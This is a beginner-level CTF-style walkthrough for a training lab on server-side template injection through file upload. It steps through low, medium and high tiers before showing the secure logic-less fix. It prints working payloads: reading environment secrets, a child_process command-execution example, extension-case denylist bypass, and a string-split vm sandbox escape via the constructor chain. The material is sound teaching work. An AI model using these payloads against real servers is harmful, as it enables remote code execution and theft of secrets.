# Lab 12 — Unrestricted File Upload / SSTI ("Snapline") · Full Walkthrough

> Beginner-friendly. Each tier is solvable; `impossible` is the secure reference with no bypass.
> The flag is `FLAG{...}` (per-instance random). Placeholders below read `FLAG{...}`.

---

## 1. The concept (in plain words)

Snapline is a "report automation" tool: you upload a **report template** and the server **renders
it** to build a report from the latest metrics. Templates can drop in values with
`${...}` — e.g. `Total: ${total}`. Handy… until you realise the server **evaluates** whatever is
inside `${...}` as code. If the server runs expressions from a file *you* uploaded, your template
*is* code running on the server. That bug has a name: **Server-Side Template Injection (SSTI)**, and
it's exactly how real reporting/invoice/email builders get popped.

**Analogy:** a print shop offers "mail-merge" templates — `Dear ${customer}` gets filled in. But
their engine will run *any* expression you put in the braces, so `${openTheSafe()}` runs too. You
didn't break their software; their software runs your instructions.

A successful SSTI usually means **Remote Code Execution (RCE)** — your code runs on the server. Here
the prize is the server's secret `FLAG` environment variable, reachable via `process.env.FLAG`.

## 2. The key technique

Every tier is beaten the same way: upload a template whose `${...}` expression the server evaluates,
and make it read `process.env.FLAG`. What changes per tier is the validation in your way:

- **low** — nothing stops you. `${process.env.FLAG}` is evaluated.
- **medium** — an **extension blacklist**. Bypass it (classic: change the case).
- **high** — **content inspection** + a **sandbox**. Bypass the text filter (build banned words from
  pieces) *and* escape the sandbox (reach the real `process` through a leaked object).
- **impossible** — expressions are never evaluated (logic-less templating), so there's nothing to do.

## 3. Setup

1. Launch Lab 12 in ZAP-LABS and open the lab URL. Sign in with **`demo` / `demo123`**.
2. **Report studio** has a **drag-and-drop dropzone** (drop or pick a `.tmpl`/`.txt` file) and a
   **"Paste a template instead"** editor. **Upload & run** renders the template; the response shows
   the rendered report, the HTTP status, and whether the server `executed` it. The **My reports**
   panel lists your uploads (size, MIME, time) with a *download raw* link.
3. A **benign** template looks like `Report for ${orgName}: total ${total}` — it interpolates the
   report data. We'll hand it something less benign.
4. Terminal users: everything is an upload to `POST /api/upload`. It accepts a **multipart** `file`
   field *or* a **raw body** with `?filename=`. Log in first:

   ```bash
   B="http://localhost:XXXXX"                     # your lab URL
   curl -s -c jar -X POST "$B/api/login" \
     -H 'content-type: application/json' \
     --data '{"username":"demo","password":"demo123"}'
   ```

   Multipart (like the browser form), or raw-body (works with every curl):

   ```bash
   printf '${process.env.FLAG}' > report.tmpl
   curl -s -b jar -F 'file=@report.tmpl' "$B/api/upload"                                  # multipart
   curl -s -b jar -H 'content-type: application/octet-stream' \
        --data-binary @report.tmpl "$B/api/upload?filename=report.tmpl"                   # raw body
   ```

## 4. Low — no validation at all

**What's going on:** every `${...}` is evaluated with full scope — `process` and `require` are in
reach.

**Browser way:** open **Paste a template instead**, set the source to:

```
${process.env.FLAG}
```

Click **Upload & run**. The rendered report *is* the flag, and the FlagBanner lights up. (Or save
that one line as `report.tmpl` and drop it on the dropzone.)

**Terminal way:**

```bash
printf '${process.env.FLAG}' > report.tmpl
curl -s -b jar -H 'content-type: application/octet-stream' \
     --data-binary @report.tmpl "$B/api/upload?filename=report.tmpl"
# {"ok":true,...,"executed":true,"output":"FLAG{...}"}
```

**What just happened:** the engine evaluated your expression as JavaScript in its own process.
Nothing sandboxed it, so `process.env.FLAG` read the server's secret. With `require` in scope you
could equally run `${require('child_process').execSync('id')}` — this is full RCE. (The report
engine even blocks `${process.exit()}` so you can't *accidentally* kill your own instance — but RCE
is RCE.)

**Lesson:** never evaluate an uploaded template as code.

## 5. Medium — extension blacklist (and why denylists leak)

**What's going on:** Snapline now refuses template/script extensions — `.tmpl`, `.ejs`, `.hbs`,
`.js`, … A plain `report.tmpl` is rejected:

```bash
printf '${process.env.FLAG}' > report.tmpl
curl -s -b jar -H 'content-type: application/octet-stream' \
     --data-binary @report.tmpl "$B/api/upload?filename=report.tmpl"
# {"ok":false,"blocked":true,"message":"Blocked file type \".tmpl\" ..."}
```

But the check compares the extension **without lower-casing it**, so it only matches lowercase.
Upload the *same bytes* with a mixed-case extension and it renders anyway:

```bash
curl -s -b jar -H 'content-type: application/octet-stream' \
     --data-binary @report.tmpl "$B/api/upload?filename=report.TMPL"
# executed:true, output: FLAG{...}
```

**Browser way:** in the paste editor, set the file name to `report.TMPL`, keep the body
`${process.env.FLAG}`, **Upload & run**.

Other real-world denylist bypasses worth knowing: a trailing dot/space (`report.tmpl.`), an
unlisted-but-still-rendered extension, or a double extension. A denylist has to foresee *every*
dangerous form — it never does.

**Lesson:** don't denylist bad extensions; **allowlist** the few good ones — and still don't evaluate
the file.

## 6. High — content inspection + a sandbox (bypass both)

**What's going on:** two defenses now stand together:

1. **Content inspection** — the upload is rejected if its text contains a dangerous identifier as a
   substring: `process`, `require`, `constructor`, `global`, `child_process`, `eval`, `import`.
2. **Sandbox** — expressions run in a locked-down `vm` context exposing only benign helpers (`data`,
   `Math`, `Date`, `JSON`). No `process`, no `require`.

The naive escape is caught by the filter:

```bash
printf '${data.constructor.constructor("return process.env.FLAG")()}' > p.tmpl
curl -s -b jar -H 'content-type: application/octet-stream' \
     --data-binary @p.tmpl "$B/api/upload?filename=p.txt"
# {"ok":false,"blocked":true,"message":"... disallowed identifier (\"process\") ..."}
```

Two holes let you win:

- The content filter matches **literal substrings**. If `process` / `constructor` never appear
  intact, they aren't flagged — so **build them from pieces**: `'con'+'structor'`, `'pro'+'cess'`.
- The sandbox passes a **real host object** (`data`) into your context. A host object's
  `.constructor` is the *host's* `Object`, and `.constructor.constructor` is the *host's* `Function`.
  Call that `Function` and the code you build runs in the **host realm**, where `this` is the real
  global — so `this.process` is the actual `process`. This is the classic `vm` sandbox escape.

**The payload** (paste it as the template, or a `report.txt`):

```
${data['con'+'structor']['con'+'structor']('return this.pro'+'cess.env.FLAG')()}
```

**Terminal way:**

```bash
cat > p.tmpl <<'EOF'
${data['con'+'structor']['con'+'structor']('return this.pro'+'cess.env.FLAG')()}
EOF
curl -s -b jar -H 'content-type: application/octet-stream' \
     --data-binary @p.tmpl "$B/api/upload?filename=report.txt"
# executed:true, output: FLAG{...}
```

**What just happened:** `data['con'+'structor']` is `data.constructor` (host `Object`); the second is
host `Function`; calling it with `'return this.process.env.FLAG'` builds a function *in the host
realm*; invoking it returns the flag. The string-splitting kept the banned words from ever appearing
literally, so the content filter never fired.

**Lesson:** a substring denylist is trivially bypassed by encoding/splitting, and a `vm` is **not** a
security boundary — especially once a host object leaks into it. Neither "clever filtering" nor "a
sandbox" makes evaluating untrusted templates safe.

## 7. Impossible — the real fix

Set the tier to `impossible` and try any payload above: it comes back with `executed: false` and an
empty (or literal) result. A *benign* template still works — `Report for ${orgName}: total ${total}`
renders `Report for Snapline: total 160` — but `${process.env.FLAG}` yields nothing.

What changed: rendering is now **logic-less**. Each `${...}` is treated as a **data-path lookup**
(resolve `orgName`, `total`, `metrics[0]` against the report data) and is **never evaluated as code**.
`${process.env.FLAG}` is just a path that doesn't exist in the data → empty; anything with parentheses
or operators isn't a valid path → ignored. There is no code path that runs the template.

In a production version you'd also: **allowlist** accepted types by real content sniffing, store
uploads **outside** any executable/served path with **random names**, and serve them back only as
attachments with `X-Content-Type-Options: nosniff` (as Snapline's *download raw* endpoint already
does). The lesson in one line: **treat every uploaded file as untrusted data you will never execute
or evaluate as code** — logic-less templating is how you interpolate data safely.

## 8. Glossary

- **Unrestricted file upload** — accepting an attacker-controlled file without adequately constraining
  what it is or what the server does with it.
- **SSTI (Server-Side Template Injection)** — injecting template syntax that the server's template
  engine evaluates, typically escalating to RCE. CWE-1336.
- **RCE (Remote Code Execution)** — running your own code on someone else's server.
- **Extension blacklist / denylist** — blocking known-bad extensions. Leaky: it must foresee every
  dangerous form. Prefer an **allowlist** of known-good types.
- **Content inspection** — examining a file's bytes/text (forbidden strings, magic numbers) to decide
  if it's allowed. Substring checks are bypassable by encoding/splitting.
- **Sandbox / `vm`** — an isolated execution context. Node's `vm` is **not** a security boundary;
  leaking any host object into it enables escape.
- **Sandbox escape (constructor chain)** — `obj.constructor.constructor` reaches a realm's `Function`
  constructor; if `obj` belongs to the host realm, you can build and run code with full host access.
- **Logic-less template** — a template that only *interpolates data* (Mustache/Handlebars-style) and
  never evaluates arbitrary expressions. The correct design for rendering untrusted templates.
- **Allowlist** — permit only an explicit set of safe values and reject everything else. The correct
  default for upload validation.
```
